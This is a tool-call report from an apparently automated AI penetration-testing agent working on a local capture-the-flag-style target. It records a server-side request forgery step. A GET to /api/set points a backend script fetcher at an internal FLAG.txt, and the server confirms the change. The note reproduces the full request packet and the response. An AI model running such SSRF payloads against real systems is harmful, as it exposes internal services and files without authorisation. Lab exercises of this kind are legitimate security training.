# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mu94kw4TeE8vWsqVUFzSRstAAt
- **Identifier**: set_script_url_param

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
max-body-size: 4096
max-requests: 100
method: GET
query:
    url: http://flask_api:8081/script?url=http://127.0.0.1:8081/FLAG.txt
redirect-times: 3
runtime_id: 4c3e1ace-7da4-45fd-95a8-1afbc4908128
timeout: 10
url: http://127.0.0.1:32887/api/set
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 79,
  "duration_ms": 3,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: GET http://127.0.0.1:32887/api/set
[info] request packet (269 bytes):
GET /api/set?url=http%3A%2F%2Fflask_api%3A8081%2Fscript%3Furl%3Dhttp%3A%2F%2F127.0.0.1%3A8081%2FFLAG.txt HTTP/1.1
Host: 127.0.0.1:32887
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] response: HTTP/1.1 200 OK (body size: 79)
[info] response packet (227 bytes):
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 02 Dec 2026 05:29:56 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 79

API URL set to: http://flask_api:8081/script?url=http://127.0.0.1:8081/FLAG.txt


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/89_do_http_request_set_script_url_param/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/89_do_http_request_set_script_url_param/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/89_do_http_request_set_script_url_param/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/89_do_http_request_set_script_url_param/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/89_do_http_request_set_script_url_param/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/89_do_http_request_set_script_url_param/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/89_do_http_request_set_script_url_param/manifest.json)
